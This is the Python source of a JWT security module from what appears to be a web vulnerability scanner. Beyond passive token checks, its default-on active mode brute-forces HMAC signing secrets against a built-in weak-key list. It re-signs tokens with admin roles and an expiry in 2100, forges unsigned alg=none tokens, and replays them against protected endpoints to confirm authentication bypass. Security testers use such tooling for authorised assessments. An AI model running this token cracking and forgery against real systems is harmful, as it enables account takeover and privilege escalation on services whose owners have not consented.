"""
JWT 安全分析模块（被动分析 + 主动利用）
Author: 火柴 | GitHub: huocai250

被动：发现 JWT → 解析 header/payload，检查 alg=none、缺 exp、敏感声明。
主动（config.exploit=True，默认开启）：
  - HS256/384/512 密钥爆破（内置常用密钥表 + `--jwt-wordlist` 自定义字典）；
  - 爆破成功 → 用同一密钥重签一个提权/延期 token，并重放请求验证是否被接受；
  - alg=none 伪造：直接把签名段清空，验证服务端是否真的接受无签名 token。
"""
import re
import json
import hmac
import base64
import hashlib
from core.scanner import BaseScanner
from core.colors import log

JWT_RE = re.compile(r'eyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]*')
SENSITIVE_CLAIMS = ["password", "passwd", "pwd", "secret", "is_admin",
                    "isadmin", "role", "roles", "admin", "priv", "authorities"]

BUILTIN_SECRETS = [
    "secret", "secretkey", "secret_key", "key", "changeme", "password",
    "123456", "1234567890", "admin", "jwt", "jwtsecret", "jwt_secret",
    "mysecret", "my_secret", "supersecret", "super_secret_key", "token",
    "tokensecret", "auth", "authkey", "appkey", "app_secret", "application",
    "default", "test", "testkey", "dev", "development", "prod", "production",
    "example", "hello", "world", "helloworld", "qwerty", "letmein",
    "your-256-bit-secret", "your_jwt_secret", "s3cr3t", "p@ssw0rd",
    "5f2b8c1e9a7d4c3b", "0123456789abcdef", "abcdef0123456789",
]

# 常见「需要鉴权」的端点：用于验证伪造 token 是否被真正接受
PROTECTED_PATHS = ["/me", "/api/me", "/profile", "/api/profile", "/account",
                   "/api/account", "/dashboard", "/user", "/api/user",
                   "/admin", "/api/admin", "/whoami"]
# 常见签发 token 的端点：用于收集样本
AUTH_PATHS = ["/login", "/api/login", "/auth", "/api/auth", "/token",
              "/api/token", "/oauth/token"]


def _b64d(seg: str) -> bytes:
    seg += "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg.encode())


def _b64e(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def sign_hs(header: dict, payload: dict, secret: str) -> str:
    """用 HMAC 密钥重新签名（HS256/384/512）。"""
    alg = str(header.get("alg", "HS256")).upper()
    h = {"HS256": hashlib.sha256, "HS384": hashlib.sha384,
         "HS512": hashlib.sha512}.get(alg, hashlib.sha256)
    head = _b64e(json.dumps(header, separators=(",", ":")).encode())
    body = _b64e(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{head}.{body}".encode()
    sig = hmac.new(secret.encode(), signing_input, h).digest()
    return f"{head}.{body}.{_b64e(sig)}"


def forge_none(header: dict, payload: dict, drop_signature=False) -> str:
    """alg=none 伪造：签名段为空或保留一个点。"""
    h = dict(header)
    h["alg"] = "none"
    head = _b64e(json.dumps(h, separators=(",", ":")).encode())
    body = _b64e(json.dumps(payload, separators=(",", ":")).encode())
    return f"{head}.{body}." if not drop_signature else f"{head}.{body}"


def verify_hs(token: str, secret: str) -> bool:
    """校验 token 的 HMAC 签名是否由该密钥生成（用原始 segment，不重编码）。"""
    parts = token.split(".")
    if len(parts) != 3:
        return False
    try:
        header = json.loads(_b64d(parts[0]) or b"{}")
    except Exception:
        return False
    alg = str(header.get("alg", "")).upper()
    h = {"HS256": hashlib.sha256, "HS384": hashlib.sha384,
         "HS512": hashlib.sha512}.get(alg)
    if h is None:
        return False
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    expected = hmac.new(secret.encode(), signing_input, h).digest()
    try:
        actual = _b64d(parts[2])
    except Exception:
        return False
    return hmac.compare_digest(expected, actual)


def crack_hs(token: str, wordlist=None):
    """对 HS* 签名做字典爆破，返回 (secret, alg) 或 (None, alg)。"""
    parts = token.split(".")
    if len(parts) != 3:
        return None, ""
    try:
        header = json.loads(_b64d(parts[0]) or b"{}")
    except Exception:
        return None, ""
    alg = str(header.get("alg", "")).upper()
    if alg not in ("HS256", "HS384", "HS512"):
        return None, alg
    candidates = list(BUILTIN_SECRETS)
    if wordlist:
        try:
            with open(wordlist, "r", encoding="utf-8", errors="ignore") as fh:
                candidates += [ln.strip() for ln in fh if ln.strip()]
        except OSError:
            pass
    for secret in candidates:
        if verify_hs(token, secret):
            return secret, alg
    return None, alg


class JWTScanner(BaseScanner):
    name = "jwt"
    passive = True

    def run(self):
        log("INFO", "JWT 安全分析（被动结构 + 主动爆破/伪造）...")
        tokens = self._collect_tokens()
        if not tokens:
            log("INFO", "  未发现 JWT")
            return
        seen = set()
        for tok in tokens:
            if tok in seen:
                continue
            seen.add(tok)
            self._analyze(tok)

    def _collect_tokens(self):
        toks = []
        for v in list(self.config.cookies.values()) + list(self.config.headers.values()):
            toks += JWT_RE.findall(str(v))
        r = self.baseline(self.target)
        if r is not None:
            blob = " ".join(f"{k}: {v}" for k, v in r.headers.items())
            toks += JWT_RE.findall(blob)
            toks += JWT_RE.findall(r.text or "")
        # 主动探测签发端点 / 受保护端点，抓 Set-Cookie 与正文里的 token
        for path in AUTH_PATHS + PROTECTED_PATHS:
            rr = self.probe_get(self.url(path))
            if rr is None:
                continue
            blob = " ".join(f"{k}: {v}" for k, v in rr.headers.items())
            toks += JWT_RE.findall(blob)
            toks += JWT_RE.findall(rr.text or "")
            if toks:
                break
        return toks

    # ---------- 分析 ----------

    def _analyze(self, token: str):
        parts = token.split(".")
        if len(parts) < 2:
            return
        try:
            header = json.loads(_b64d(parts[0]) or b"{}")
            payload = json.loads(_b64d(parts[1]) or b"{}")
        except Exception:
            return

        short = token[:16] + "…"
        alg = str(header.get("alg", "")).lower()
        log("VULN", f"发现 JWT: {short} (alg={header.get('alg')})")

        if alg == "none":
            self.add("JWT 安全", "HIGH",
                     "JWT 使用 alg=none，签名可被绕过/伪造",
                     evidence=f"header={header}", url=self.target,
                     tag=f"jwt-none:{short}")
        elif alg.startswith("hs"):
            self.add("JWT 安全", "LOW",
                     f"JWT 使用对称算法 {header.get('alg')}；密钥泄露即可伪造",
                     evidence=f"alg={header.get('alg')}", url=self.target,
                     confidence="信息", tag=f"jwt-hs:{short}")

        if "exp" not in payload:
            self.add("JWT 安全", "MEDIUM",
                     "JWT 缺少 exp（过期时间），token 永久有效",
                     evidence=f"claims={list(payload.keys())}", url=self.target,
                     tag=f"jwt-noexp:{short}")

        hit = [c for c in SENSITIVE_CLAIMS if c in
               [str(k).lower() for k in payload.keys()]]
        if hit:
            self.add("JWT 安全", "LOW",
                     f"JWT payload 含敏感/权限声明: {', '.join(hit)}（payload 未加密）",
                     evidence=f"claims={list(payload.keys())}", url=self.target,
                     confidence="信息", tag=f"jwt-claim:{short}")

        if getattr(self.config, "passive", False):
            return                      # 真被动：不爆破、不伪造、不重放
        if not getattr(self.config, "exploit", True):
            return

        # ---------- 主动：爆破 + 伪造 ----------
        if alg.startswith("hs"):
            secret, _ = crack_hs(token, getattr(self.config, "jwt_wordlist", None))
            if secret:
                log("VULN", f"[JWT] 密钥爆破成功: {secret!r}")
                self.add("JWT 安全", "CRITICAL",
                         f"JWT HS 密钥可爆破（已破解: {secret!r}），可任意伪造身份",
                         evidence=f"token={short} secret={secret}",
                         url=self.target, confidence="确认",
                         tag=f"jwt-cracked:{short}")
                self.ctx.store.add_token(self.target, "jwt-secret", secret,
                                         note=f"alg={alg}")
                self._forge_and_verify(header, payload, secret, token)
            else:
                log("INFO", "  JWT 密钥未在字典中（可用 --jwt-wordlist 指定更大字典）")

        # alg=none 伪造验证
        self._none_verify(header, payload)

    def _forge_and_verify(self, header, payload, secret, token):
        """用破解出的密钥重签一个提权/延期 token，并重放验证是否被接受。"""
        crafted = dict(payload)
        crafted["exp"] = 4102444800  # 2100-01-01
        for claim in ("is_admin", "admin", "isadmin"):
            if claim in crafted:
                crafted[claim] = True
        for claim in ("role", "roles"):
            if claim in crafted:
                crafted[claim] = "admin" if isinstance(crafted[claim], str) else ["admin"]
        forged = sign_hs(dict(header), crafted, secret)
        if self._replay(forged, token):
            self.add("JWT 安全", "CRITICAL",
                     "伪造 JWT 已被服务端接受（密钥破解 + 重签验证通过）",
                     evidence=f"forged={forged[:40]}… secret={secret}",
                     url=self.target, confidence="确认",
                     tag=f"jwt-forged:{token[:16]}")

    def _none_verify(self, header, payload):
        forged = forge_none(header, payload)
        if self._replay(forged, None, expect_change=True):
            self.add("JWT 安全", "HIGH",
                     "服务端接受 alg=none 的无签名 token（可完全绕过鉴权）",
                     evidence=f"forged={forged[:48]}…", url=self.target,
                     confidence="确认", tag=f"jwt-algnone:{forged[:16]}")

    def _anon_get(self, url, headers=None):
        """不带任何既有凭据的「未认证」请求（显式 headers 除外）。

        此前自建 session 只清 Cookie、却保留了配置里的 Authorization
        等自定义头，基线请求其实是已认证的，伪造 token 的对照失效。
        现走框架 anonymous 会话：Cookie/Authorization/自定义头全剥，
        作用域/重定向/限速/预算也一并受约束；调用方显式传的伪造
        Authorization/Cookie 是探针本身，原样发送。
        """
        if getattr(self.config, "passive", False) \
                or not getattr(self.config, "exploit", True):
            return None
        return self.get(url, headers=headers or None, anonymous=True)

    def _replay(self, forged, original, expect_change=False):
        """在「需要鉴权」的端点上重放伪造 token，只有鉴权被绕过才算命中。

        判据：该端点不带 token 时是 401/403，带上伪造 token 后变 2xx。
        公开可访问的端点（如首页）永远 200，不能作为「token 被接受」的证据。
        """
        variants = [
            {"Authorization": f"Bearer {forged}"},
            {"Authorization": forged},
            {"Cookie": f"token={forged}"},
            {"Cookie": f"access_token={forged}"},
            {"Cookie": f"jwt={forged}"},
        ]
        endpoints = [self.url(p) for p in PROTECTED_PATHS]
        for ep in endpoints:
            base = self._anon_get(ep)
            if base is None or base.status_code not in (401, 403):
                continue          # 公开端点或不可达，不能作为鉴权判据
            for headers in variants:
                r = self._anon_get(ep, headers=headers)
                if r is not None and 200 <= r.status_code < 300:
                    log("VULN", f"[JWT] 伪造 token 被 {ep} 接受（原状态 {base.status_code}）")
                    return True
        return False
